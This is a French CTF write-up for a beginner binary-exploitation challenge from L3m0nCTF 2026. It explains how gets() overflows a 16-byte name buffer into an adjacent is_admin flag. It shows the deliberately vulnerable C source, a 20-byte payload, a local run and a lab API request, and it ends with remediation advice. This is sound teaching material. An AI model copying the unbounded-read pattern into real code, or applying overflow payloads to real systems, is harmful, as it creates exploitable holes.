---
title: "Overflowing Ooze"
platform: "L3m0nCTF 2026"
category: "pwn"
difficulty: "Easy"
os: "—"
date: 2026-12-01
author: "kadohack12"
author_github: "kadohack12"
tags: [l3m0nctf-2026, pwn, beginner]
status: published
---

# Overflowing Ooze

| | |
|---|---|
| **Catégorie** | Binary Exploitation (pwn) |
| **Difficulté** | Easy |
| **Points** | 75 |
| **Tags** | Memory & the stack, Buffers, gets(), Buffer overflow |
| **Lien** | https://beginner.l3m0nctf.xyz/c/overflowing-ooze |
| **Drapeau** | `L3m0n{...}` |

---

## 1. Énoncé

> Le badge a de la place pour 16 lettres. Que se passe-t-il si vous en écrivez 17 ?
> Débordez le tampon pour que `is_admin` devienne non nul, sans faire planter le programme.

Le défi tourne dans un **visualiseur de pile** en ligne (`/lab/pwn/ooze`) ; le
binaire et la source sont fournis (`ooze`, `ooze.c`).

## 2. Concept : pile, buffers et `gets()`

La mémoire est une grande suite d'octets adressables. Les variables locales
d'une fonction sont stockées côte à côte sur la **pile** (*stack*).

```c
struct {
    char name[16];   // 16 octets
    int  is_admin;   // juste après, 4 octets
} badge;
```

Rien ne sépare physiquement `name` de `is_admin`. Un **buffer** de 16 octets
accepte 16 octets, mais une chaîne C se termine par un octet nul `\0`.

La fonction **`gets()`** lit une ligne **sans aucune limite de taille** : elle
écrit tant que l'utilisateur tape. Si l'entrée dépasse 16 octets, elle **déborde**
dans `is_admin`.

## 3. Analyse de la source

```c
int main(void) {
    struct {
        char name[16];     /* 16 bytes for your name tag    */
        int  is_admin;     /* sits right after it in memory */
    } badge;

    badge.is_admin = 0;
    puts("Welcome to the Slime Lab! Write your name on the badge:");
    gets(badge.name);                   /* <-- no length check! */

    printf("Hello, %s!\n", badge.name);
    printf("is_admin = %d\n", badge.is_admin);

    if (badge.is_admin != 0) {
        puts("Admin badge detected. The ooze lets you through...");
        print_flag();
    }
    /* ... */
}
```

Disposition mémoire (adresses croissantes) :

```
offset 0                     16          20         24        32
       +---------------------+-----------+----------+---------+
       | name[16]            | is_admin  | padding  | rbp/ret |
       +---------------------+-----------+----------+---------+
```

## 4. Résolution

### 4.1 Le piège des 16 caractères

Si on envoie exactement 16 caractères, `gets()` ajoute un `\0` final à l'offset
16, c'est-à-dire dans le **premier octet de `is_admin`**. Résultat :
`is_admin = 0x000000??` → le premier octet est remis à zéro, et selon les octets
suivants ça peut rester nul. Il faut donc **au moins 17** caractères, et surtout
au moins un octet non nul dans `is_admin`.

### 4.2 Le payload

On envoie 20 `A` (`0x41`) :

- les 16 premiers remplissent `name` ;
- les 4 suivants écrivent `0x41414141` dans `is_admin` (= 1094795585 ≠ 0).

```python
payload = "A" * 20
```

### 4.3 Exécution locale

```bash
$ python3 -c "print('A'*20)" | ./ooze
Welcome to the Slime Lab! Write your name on the badge:
Hello, AAAAAAAAAAAAAAAAAAAA!
is_admin = 1094795585
Admin badge detected. The ooze lets you through...
Here is your flag: L3m0n{...}
```

> En local, il faut un fichier `flag.txt` à côté du binaire (fourni dans ce
> dossier pour la reproduction).

### 4.4 Via le lab en ligne

Le visualiseur envoie le payload à `POST /lab/pwn/ooze/run` (JSON `{"input": ...}`).
Réponse (sauvegardée dans `lab_response.json`) :

```json
{
  "var": 1094795585,
  "var_hex": "0x41414141",
  "win": true,
  "flag": "L3m0n{...}"
}
```

### 4.5 Script

`solve.py` :

```bash
# local
python3 solve.py
# en ligne
python3 solve.py --remote
```

### 4.6 Ne pas déborder trop loin

Juste après `is_admin` viennent le padding, `rbp` puis l'**adresse de retour**.
Si on écrit beaucoup trop (des centaines d'octets), on écrase l'adresse de
retour avec `0x4141414141414141` → le programme tente de sauter à une adresse
inexistante → **Segmentation fault**. C'est le principe du *ret2win* (exploité
dans les défis avancés), mais ici on veut juste rester dans `is_admin`.

## 5. Drapeau

```
L3m0n{...}
```

## 6. Ce qu'il faut retenir

- Un buffer de taille fixe ne protège pas si la lecture n'est pas bornée.
- `gets()` est **dangereux** et a été retiré de C11.
- La disposition des variables locales sur la pile est déterministe (surtout
  dans une `struct`), ce qui rend le débordement prévisible.
- Trop déborder → crash (adresse de retour corrompue).

## 7. Remédiation

- Ne jamais utiliser `gets()`. Utiliser `fgets(buf, sizeof buf, stdin)`.
- Valider la longueur des entrées.
- Compiler avec les protections modernes : `-fstack-protector-strong`,
  `-D_FORTIFY_SOURCE=2`, PIE, NX, ASLR.
- Ne jamais stocker une décision de sécurité (`is_admin`) dans une variable
  adjacente à une entrée utilisateur non bornée.
